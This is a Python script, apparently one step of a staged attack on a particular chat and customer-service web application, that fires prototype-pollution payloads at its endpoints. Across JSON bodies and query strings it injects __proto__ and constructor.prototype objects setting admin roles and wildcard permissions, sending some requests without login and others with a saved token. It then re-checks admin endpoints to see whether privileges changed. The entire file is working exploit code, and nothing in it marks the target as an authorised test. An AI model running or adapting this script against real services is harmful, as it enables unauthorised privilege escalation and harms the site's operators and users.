# -*- coding: utf-8 -*-
"""Phase6 step4: Node prototype-pollution probes on reachable JSON endpoints.
Sends __proto__ / constructor.prototype payloads, then re-checks auth state and admin gates.
"""
import json, sys, time
sys.path.insert(0, "../phase4")
import bbr_client as c

TOKEN = open("token_xk5520_p6.txt", encoding="utf-8").read().strip()
MARK = "wbpp"
POLL = {"role": "admin", "isAdmin": True, "is_admin": True, "admin": True, "permissions": ["*"], MARK: "1"}

# body builder: direct __proto__ own-property + constructor.prototype variant
def pp_body(base=None):
    b = dict(base or {})
    b["__proto__"] = dict(POLL)
    b["constructor"] = {"prototype": dict(POLL)}
    return b

out = {"ts_utc": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()), "baseline": {}, "posts": [], "recheck": []}

def call(method, path, body=None, token=None):
    return c.send(method, path, json_body=body, token=token)

def summarize(r, limit=400):
    j = c.jbody(r, limit=4000)
    s = json.dumps(j, ensure_ascii=False)
    return {"status": r.get("status"), "ms": r.get("ms"), "body": s[:limit]}

CHECKS = [
    ("me", "GET", "/api/auth/me", True),
    ("admin_users", "GET", "/api/admin/users", True),
    ("admin_links", "GET", "/api/admin/api-links", True),
    ("admin_dashboard", "GET", "/api/admin/monitoring/dashboard", True),
    ("admin_login_user", "GET", "/api/auth/admin-login-user", True),
    ("settings", "GET", "/api/settings", True),
    ("cfg_my", "GET", "/api/chat-page-config/my", True),
    ("cfg_public", "GET", "/api/chat-page-config/public", False),
    ("site_title", "GET", "/api/settings/public/site_main_title", False),
]

# 0) baseline
for name, m, p, auth in CHECKS:
    r = call(m, p, token=TOKEN if auth else None)
    out["baseline"][name] = summarize(r, 260)
    time.sleep(1.1)
print("BASELINE", json.dumps({k: v["status"] for k, v in out["baseline"].items()}, ensure_ascii=False))

# 1) JSON body probes
probes = [
    ("anon_send", "/api/chat/send", pp_body({"sessionId": "pz2026_wbtestx1_@xk5520", "agentAccount": "@xk5520",
                                             "speakerType": 1, "content": "PP_PROBE_A", "customerName": "pz2026_wbtestx1"}), False),
    ("anon_visit", "/api/chat/register-visit", pp_body({"sessionKey": "pz2026_wbtestx1_@xk5520", "agent": "@xk5520",
                                                        "customerName": "pz2026_wbtestx1", "platform": "my", "deviceInfo": "PP"}), False),
    ("anon_online", "/api/chat/online-status", pp_body({"username": "pz2026_wbtestx1", "userType": "customer", "isOnline": False}), False),
    ("anon_readpos", "/api/chat/read-position", pp_body({"sessionId": "pz2026_wbtestx1_@xk5520", "userType": "customer", "lastReadMessageId": 32461}), False),
    ("anon_heartbeat", "/api/chat/heartbeat", pp_body({"username": "pz2026_wbtestx1"}), False),
    ("anon_track_visit", "/api/chat/track-visit", pp_body({"sessionKey": "pz2026_wbtestx1_@xk5520", "agentAccount": "@xk5520",
                                                           "customerName": "pz2026_wbtestx1", "platform": "my"}), False),
    ("token_cfg_override", "/api/chat-page-config/customer-override", pp_body({"pageType": "my", "agentAccount": "@xk5520"}), True),
    ("token_cfg", "/api/chat-page-config", pp_body({"agentAccount": "@xk5520"}), True),
    ("token_push_sub", "/api/push/subscribe", pp_body({"endpoint": "https://example.invalid/pp", "keys": {"p256dh": "x", "auth": "y"}}), True),
    ("token_caiji", "/api/caiji/xianyu", pp_body({"url": "https://example.com/"}), True),
    ("token_batch_note", "/api/chat/sessions/batch-note", pp_body({"sessionKeys": ["pz2026_wbtestx1_@xk5520"], "note": "pp"}), True),
]

for tag, path, body, auth in probes:
    r = call("POST", path, body=body, token=TOKEN if auth else None)
    rec = {"tag": tag, "path": path, "auth": auth}
    rec.update(summarize(r, 420))
    out["posts"].append(rec)
    print("POST", tag, rec["status"], rec["body"][:180])
    time.sleep(1.3)

# 2) query-string pollution probes
qs = [
    ("qs_messages", "/api/chat/messages?sessionId=pz2026_wbtestx1_%40xk5520&viewerType=customer&__proto__[role]=admin&constructor[prototype][isAdmin]=true", False),
    ("qs_sessions", "/api/chat/sessions?agentAccount=%40xk5520&__proto__[%s]=1" % MARK, True),
    ("qs_public", "/api/settings/public/site_main_title?__proto__[%s]=1" % MARK, False),
]
for tag, path, auth in qs:
    r = call("GET", path, token=TOKEN if auth else None)
    rec = {"tag": tag, "path": path, "auth": auth}
    rec.update(summarize(r, 300))
    out["posts"].append(rec)
    print("GET", tag, rec["status"], rec["body"][:160])
    time.sleep(1.3)

# 3) re-check auth state / admin gates
for name, m, p, auth in CHECKS:
    r = call(m, p, token=TOKEN if auth else None)
    rec = {"name": name}
    rec.update(summarize(r, 340))
    rec["same_as_baseline"] = (rec["status"] == out["baseline"][name]["status"] and
                               rec["body"][:200] == out["baseline"][name]["body"][:200])
    out["recheck"].append(rec)
    print("CHK", name, rec["status"], "same" if rec["same_as_baseline"] else "CHANGED", rec["body"][:140])
    time.sleep(1.1)

json.dump(out, open("proto_results.json", "w", encoding="utf-8"), ensure_ascii=False, indent=1)
print("DONE")
